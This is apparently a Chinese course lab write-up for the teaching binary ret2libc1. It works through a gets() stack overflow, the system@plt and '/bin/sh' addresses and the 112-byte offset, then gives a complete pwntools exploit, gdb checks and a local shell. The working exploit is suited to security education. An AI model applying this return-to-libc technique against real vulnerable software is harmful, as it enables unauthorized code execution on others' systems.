# ret2libc1

> 讲义《实验 2 讲解 2026》第 39～48 页。样本是讲义配套的 i386 动态链接程序，本地文件名 `ret2libc1`。利用 `main` 里 `gets` 的栈溢出覆盖返回地址，`ret` 到 `system@plt`，参数取 `.rodata` 里的 `"/bin/sh"`，拿到 shell。

## 1. 样本与防护

| 项目 | 记录 |
| --- | --- |
| 题目二进制 | [`ret2libc1`](ret2libc1)，9989 字节 |
| SHA-256 | `c5603c89e49279a685d515b16721a7a219e8c4b99884aa6ae1a7899619389344` |
| 类型 | ELF 32-bit LSB executable，Intel 80386，动态链接，带调试信息，未 strip |
| 来源 | 讲义第 39～48 页配套样本（`ret2libc1.c`，GCC 4.8.4，`-m32 -g -fno-stack-protector`） |
| 实验环境 | WSL2 Ubuntu 22.04.5，glibc 2.35，pwntools 4.15.1，ASLR 默认开启 |

`checksec`：

```
[*] '.../labs/classroom/ret2libc1/ret2libc1'
    Arch:       i386-32-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x8048000)
    Stripped:   No
    Debuginfo:  Yes
```

- **No canary**：`gets` 写穿栈帧时没有检测，可以一路覆盖到返回地址。
- **NX enabled**：栈不可执行，不能走 ret2shellcode 的老路；但可以复用程序里已有的指令和 libc 函数，这正是 ret2libc。
- **No PIE**：代码段固定在 `0x08048000`，`system@plt` 和 `"/bin/sh"` 可以直接写成常量。
- **Partial RELRO**：本题不改写 GOT，与利用无关。
- 动态链接：本机 `ldd` 指向 `/lib/i386-linux-gnu/libc.so.6`（glibc 2.35）；讲义截图是 2.31，但本题地址都取自二进制，libc 版本不影响 payload。

`file`：

```
ELF 32-bit LSB executable, Intel 80386, version 1 (SYSV), dynamically linked,
interpreter /lib/ld-linux.so.2, for GNU/Linux 2.6.24,
BuildID[sha1]=fb89c86b266de4ff294489da59959a62f7aa1e61,
with debug_info, not stripped
```

`ldd`：

```
linux-gate.so.1 (...)
libc.so.6 => /lib/i386-linux-gnu/libc.so.6 (...)
/lib/ld-linux.so.2 (...)
```

括号里的加载地址随 ASLR 变化，这里只看库路径。

## 2. 程序在做什么

`main`（`0x08048618`）的关键指令：

```asm
08048618 <main>:
 ...
 8048677: lea  eax,[esp+0x1c]      ; buf
 804867b: mov  DWORD PTR [esp],eax
 804867e: call 8048430 <gets@plt>  ; 无长度检查
 ...
 8048688: leave
 8048689: ret
```

`gets` 不接收长度参数，输入多长就写多长，返回地址可以被覆盖。

`secure`（`0x080485cd`）：

```asm
080485cd <secure>:
 ...
 80485da: call time@plt
 80485e2: call srand@plt
 80485e7: call rand@plt
 80485ec: mov  DWORD PTR [ebp-0xc],eax   ; secretcode
 80485ef: lea  eax,[ebp-0x10]
 80485fd: call __isoc99_scanf@plt        ; scanf("%d", &input)
 8048602: mov  eax,DWORD PTR [ebp-0x10]
 8048605: cmp  eax,DWORD PTR [ebp-0xc]
 8048608: jne  8048616
 804860a: mov  DWORD PTR [esp],0x804872b ; "shell!?"
 8048611: call 8048460 <system@plt>
```

`secure` 确实调用了 `system`，但要先猜中 `rand()`，而且参数是 `"shell!?"`，不是 `"/bin/sh"`。所以它不是利用点；它的作用是让链接器在二进制里保留 `system@plt`。

## 3. 三个关键值

### 3.1 `system@plt = 0x08048460`

```bash
objdump -d -M intel -j .plt ret2libc1 | sed -n '/<system@plt>/,+4p'
```

```
08048460 <system@plt>:
 8048460: ff 25 18 a0 04 08     jmp    DWORD PTR ds:0x804a018
 8048466: 68 18 00 00 00        push   0x18
 804846b: e9 b0 ff ff ff        jmp    8048420 <.plt>
```

`readelf -r` 也能看到 `system` 的 GOT 槽在 `0x0804a018`。

为什么用 `@plt`：

- libc 基址受 ASLR 影响，每次运行都变；要拿 `system` 的真实地址，得先泄露 libc，这是 ret2libc3 的内容。
- `system@plt` 在二进制里，No PIE 所以地址固定；第一次调用由动态链接器把真实地址填进 GOT。
- 因此本题不需要 libc 基址，ASLR 开不开都能打。

### 3.2 `"/bin/sh" = 0x08048720`

```bash
strings -a -t x ret2libc1 | grep '/bin/sh'
# 720 /bin/sh

objdump -s -j .rodata ret2libc1
# 8048718 ... 2f62696e 2f736800  ......../bin/sh.
```

`.rodata` 的虚拟地址是 `0x08048718`，字符串在文件偏移 `0x720`，所以：

```
0x08048718 + 0x8 = 0x08048720
```

验证：

```gdb
(gdb) x/s 0x08048720
0x8048720: "/bin/sh"
```

这是二进制里的字符串，不是 libc 里的；libc 里虽然也有，但地址未知，本题不用。

### 3.3 偏移 `0x70 = 112`

`main` 的序言：

```asm
push ebp
mov  ebp, esp
and  esp, 0xfffffff0
add  esp, 0xffffff80
...
buf = [esp+0x1c]
```

在 `main` 入口，`esp ≡ 12 (mod 16)`（`call` 压了 4 字节返回地址）；`push ebp` 后 `ebp ≡ 8 (mod 16)`。于是：

- `and esp, -16`：`esp = ebp - 8`；
- `add esp, -0x80`：`esp = ebp - 0x88`；
- `buf = esp + 0x1c = ebp - 0x6c`；
- 返回地址在 `ebp + 4`；
- 距离 = `0x6c + 4 = 0x70`。

栈上布局：

| 栈位置 | 内容 | 距 buf 起点 |
| --- | --- | --- |
| `ebp-0x6c` ～ `ebp-0x09` | `buf[100]` | `0x00` ～ `0x63` |
| `ebp-0x08` ～ `ebp-0x01` | 8 字节对齐填充 | `0x64` ～ `0x6b` |
| `ebp+0x00` ～ `ebp+0x03` | 保存的 ebp | `0x6c` ～ `0x6f` |
| `ebp+0x04` ～ `ebp+0x07` | 返回地址 | **`0x70`** ～ `0x73` |

实测（`cyclic 200`，在 `main` 的 `ret` 处断）：

```
Breakpoint 1, 0x08048689 in main ()
ESP=0xffffd41c EBP=0x62616163
0xffffd41c: 0x62616164
```

`pwn cyclic -l 0x62616164` 返回 **112**。

栈地址每次运行都不同（ASLR），这里只是一次输出，截图里会是另一个地址；关键是 `[esp]` 为 `0x62616164`，反查固定为 112。

注意：IDA 里 `char s[100]; // [ebp-64h]` 是按 `esp = ebp - 0x80` 静态推的，没有算 `and` 造成的 8 字节偏移；`0x64 + 4 = 0x68` 不是本题的偏移。以 cyclic 实测和 `0x6C + 4` 为准。

## 4. 栈帧与 payload

32 位 cdecl：`[esp]` 是返回地址，`[esp+4]` 是第一个参数。

```
低地址                                                          高地址
+------------------+------------------+------------------+------------------+
| 'A' * 112        | system@plt       | 0xcccccccc       | 0x08048720       |
| 填满 buf/对齐/ebp| 0x08048460       | 占位返回地址     | "/bin/sh"        |
+------------------+------------------+------------------+------------------+
                    ^ ret 的目标        ^ system 的返回地址  ^ system 的参数
```

payload 偏移：

| 偏移 | 长度 | 内容 | 作用 |
| --- | --- | --- | --- |
| `0x00` ～ `0x6b` | 108 | `'A'` | `buf[100]` + 8 字节对齐填充 |
| `0x6c` ～ `0x6f` | 4 | `'A'` | 覆盖保存的 ebp |
| `0x70` ～ `0x73` | 4 | `0x08048460` | main 的返回地址 → `system@plt` |
| `0x74` ～ `0x77` | 4 | `0xcccccccc` | system 的占位返回地址 |
| `0x78` ～ `0x7b` | 4 | `0x08048720` | system 的参数 `"/bin/sh"` |

```python
payload  = b'A' * 0x70
payload += p32(0x08048460)   # main 的返回地址
payload += p32(0xcccccccc)   # system 的占位返回地址
payload += p32(0x08048720)   # system("/bin/sh")
```

占位返回地址不能省：`ret` 到 `system@plt` 后，esp 指向它；如果只写 `system + "/bin/sh"`，system 会把 `"/bin/sh"` 当成自己的返回地址，把后面的栈内容当成参数，直接崩。

`0xcccccccc` 只是一个标记；shell 退出后 system 会 ret 到它并触发 SIGSEGV，但不影响已经拿到的 shell。想干净收尾可以换成 `exit@plt`。

## 5. exploit.py

[`exploit.py`](exploit.py)：

```python
from pwn import *

context(arch='i386', os='linux', log_level='info')

SYSTEM_PLT = 0x08048460
BIN_SH     = 0x08048720
OFFSET     = 0x70

payload  = b'A' * OFFSET
payload += p32(SYSTEM_PLT)
payload += p32(0xcccccccc)
payload += p32(BIN_SH)

p = process('./ret2libc1')
p.recvuntil(b'RET2LIBC >_<\n')
p.sendline(payload)
p.interactive()
```

运行：

```bash
python3 exploit.py
```

拿到 `$` 后敲 `id`、`pwd` 即可。

## 6. 实测

### 6.1 在 `system@plt` 入口看栈

先生成 payload 文件：

```bash
python3 -c 'from pwn import *; open("/tmp/payload","wb").write(b"A"*0x70 + p32(0x08048460) + p32(0xcccccccc) + p32(0x08048720))'
```

```gdb
(gdb) b *0x08048460
(gdb) run < /tmp/payload
(gdb) x/3wx $esp
(gdb) x/s 0x08048720
```

```
EIP=0x8048460 ESP=0xffffd420 EBP=0x41414141
0xffffd420: 0xcccccccc  0x08048720  0xffffd400
0x8048720: "/bin/sh"
```

栈顶是占位返回地址，`[esp+4]` 正好是 `"/bin/sh"`。`ebp` 被覆盖成 `0x41414141` 不影响 system。

这里和截图 03 不是同一次运行，栈地址随 ASLR 不同（截图里是 `0xffffcce0`），看 `[esp]`、`[esp+4]` 的相对布局即可。

### 6.2 拿 shell

```
$ python3 exploit.py
[+] Starting local process './ret2libc1': pid ...
[*] Switching to interactive mode
$ id
uid=1000(jyl1st) gid=1000(jyl1st) groups=...
$ pwd
/mnt/e/课程/.../labs/classroom/ret2libc1
$ whoami
jyl1st
```

自动化验证时把最后一条命令换成 `sendline(b'echo PWNED; id; pwd; exit')`，同样得到 `PWNED` 和上面的 uid，说明不是偶然。

shell 里 `exit` 后进程收到 SIGSEGV（`exit code -11`），因为 system 返回到 `0xcccccccc`；命令已经执行完，属预期现象。

完整终端记录：`evidence/logs/ret2libc1-20261127.log`（工作区本地，不进源码仓库）。

## 7. 结论与局限

- 本题不注入任何新代码：只改写返回地址，复用二进制里的 `system@plt` 和 `"/bin/sh"`。NX 挡的是“执行栈上的数据”，挡不住“ret 到已有函数”。
- 只用二进制内固定地址，不依赖 libc 基址；即使 ASLR 开启也能稳定利用。
- `system@plt` 第一次调用会走动态链接器，之后 GOT 里是真实地址；`Partial RELRO` 不影响这次调用。
- 偏移 `0x70` 由 `main` 的栈对齐决定，换编译器、换样本都可能变化，必须用 cyclic 实测，不能照抄。
- 本机 glibc 2.35 与讲义截图 2.31 不同，但 payload 中的地址都在二进制里，libc 版本只影响 `system` 的内部实现；本题实测正常。
- 只在本机 WSL 验证，未对远程环境复现。

## 8. 截图

| 文件 | 内容 | 状态 |
| --- | --- | --- |
| [`screenshots/ret2libc1_01_checksec.png`](screenshots/ret2libc1_01_checksec.png) | `file`、`checksec`、`ldd` | 已截 |
| [`screenshots/ret2libc1_02_offset_cyclic.png`](screenshots/ret2libc1_02_offset_cyclic.png) | `cyclic` 崩溃值 `0x62616164`，`pwn cyclic -l` 得 112 | 已截 |
| [`screenshots/ret2libc1_03_system_stack.png`](screenshots/ret2libc1_03_system_stack.png) | `system@plt` 入口：`[esp]=0xcccccccc`、`[esp+4]=0x08048720`、`x/s` 显示 `"/bin/sh"` | 已截 |
| [`screenshots/ret2libc1_04_shell.png`](screenshots/ret2libc1_04_shell.png) | `python3 exploit.py` 后 `id`、`pwd`、`whoami` | 已截 |

截图 02 里的 gdb 栈地址（`0xffffccdc`）与正文示例（`0xffffd41c`）不是同一次运行，ASLR 下每次不同；截图 03 同理。判断依据是 `[esp]` 的值和 `[esp+4]` 指向 `"/bin/sh"`，不是固定地址。
